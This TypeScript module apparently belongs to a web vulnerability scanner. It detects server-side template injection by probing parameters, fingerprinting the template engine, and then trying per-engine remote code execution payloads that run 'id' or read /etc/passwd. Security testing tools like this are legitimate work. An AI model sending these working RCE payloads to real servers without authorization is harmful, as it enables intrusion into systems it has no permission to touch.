import type { RequestCoordinator } from '../shared/request-coordinator';
import type { HttpRequest, HttpResponse } from '../shared/types/common';

export type SSTIEngine =
  | 'jinja2' | 'twig' | 'freemarker' | 'velocity' | 'spring_el'
  | 'erb' | 'mako' | 'pebble' | 'handlebars' | 'unknown';

export interface SSTIResult {
  detected: boolean;
  engine: SSTIEngine;
  confidence: number;
  evidence_payload: string | null;
  evidence_response: HttpResponse | null;
  rce_possible: boolean;
}

// 엔진 감지 프로브: 결과 → 엔진 매핑
const ENGINE_PROBES: Array<{
  payload: string;
  expected: string;
  engines: SSTIEngine[];
}> = [
  { payload: '{{7*7}}', expected: '49', engines: ['jinja2', 'twig', 'mako', 'handlebars'] },
  { payload: "{{7*'7'}}", expected: '7777777', engines: ['jinja2'] },
  { payload: "{{7*'7'}}", expected: '49', engines: ['twig'] },
  { payload: '${7*7}', expected: '49', engines: ['freemarker', 'velocity'] },
  { payload: '#{7*7}', expected: '49', engines: ['spring_el', 'pebble'] },
  { payload: '<%= 7*7 %>', expected: '49', engines: ['erb'] },
];

// 엔진별 RCE 페이로드
const RCE_PAYLOADS: Record<Exclude<SSTIEngine, 'unknown'>, string[]> = {
  jinja2: [
    "{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}",
    "{{ ''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read() }}",
  ],
  twig: [
    '{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}',
  ],
  freemarker: [
    '<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }',
  ],
  velocity: [
    '#set($str=$class.inspect("java.lang.String").type) #set($ex=$class.inspect("java.lang.Runtime").type.getRuntime().exec("id"))',
  ],
  spring_el: [
    '#{T(java.lang.Runtime).getRuntime().exec("id")}',
  ],
  erb: [
    '<%= `id` %>',
    '<%= system("id") %>',
  ],
  mako: [
    '<%\nimport os\nos.popen("id").read()\n%>',
  ],
  pebble: [
    '{% set ex = "java.lang.Runtime".toClass().getRuntime().exec("id") %}',
  ],
  handlebars: [
    "{{#with \"s\" as |string|}}{{#with \"e\"}}{{#with split as |conslist|}}{{this.pop}}{{this.push (lookup string.sub \"constructor\")}}{{/with}}{{/with}}{{/with}}",
  ],
};

export class SSTIDetector {
  constructor(private coordinator: RequestCoordinator, private agent_id: string) {}

  async detect(base_request: HttpRequest, param: string, baseline: string): Promise<SSTIResult> {
    const engine_candidates = new Map<SSTIEngine, number>();
    let evidence_payload: string | null = null;
    let evidence_response: HttpResponse | null = null;

    for (const probe of ENGINE_PROBES) {
      try {
        const resp = await this.send(base_request, param, `${baseline}${probe.payload}`);
        if (resp.body.includes(probe.expected)) {
          for (const eng of probe.engines) {
            engine_candidates.set(eng, (engine_candidates.get(eng) ?? 0) + 1);
          }
          if (!evidence_payload) {
            evidence_payload = probe.payload;
            evidence_response = resp;
          }
        }
      } catch {
        // ignore
      }
    }

    if (engine_candidates.size === 0) {
      return {
        detected: false,
        engine: 'unknown',
        confidence: 0,
        evidence_payload: null,
        evidence_response: null,
        rce_possible: false,
      };
    }

    // 가장 많이 일치한 엔진 선택
    const [top_engine] = Array.from(engine_candidates.entries()).sort((a, b) => b[1] - a[1])[0];

    // RCE 페이로드 시도
    let rce_possible = false;
    if (top_engine !== 'unknown') {
      const rce_list = RCE_PAYLOADS[top_engine];
      for (const rce of rce_list) {
        try {
          const resp = await this.send(base_request, param, `${baseline}${rce}`);
          // id 명령 출력 패턴 (uid=... gid=... groups=...)
          if (/uid=\d+|gid=\d+/.test(resp.body)) {
            rce_possible = true;
            evidence_payload = rce;
            evidence_response = resp;
            break;
          }
        } catch {
          // ignore
        }
      }
    }

    return {
      detected: true,
      engine: top_engine,
      confidence: rce_possible ? 0.98 : 0.85,
      evidence_payload,
      evidence_response,
      rce_possible,
    };
  }

  private async send(base: HttpRequest, param: string, value: string): Promise<HttpResponse> {
    try {
      const url = new URL(base.url);
      if (url.searchParams.has(param) || base.method === 'GET') {
        url.searchParams.set(param, value);
        return this.coordinator.execute(this.agent_id, { ...base, url: url.toString() });
      }
    } catch {
      // fallthrough
    }

    let body = base.body;
    if (body && body.trim().startsWith('{')) {
      try {
        const obj = JSON.parse(body) as Record<string, unknown>;
        obj[param] = value;
        body = JSON.stringify(obj);
      } catch {
        // ignore
      }
    } else if (body) {
      const p = new URLSearchParams(body);
      p.set(param, value);
      body = p.toString();
    } else {
      body = `${param}=${encodeURIComponent(value)}`;
    }

    return this.coordinator.execute(this.agent_id, { ...base, body });
  }
}
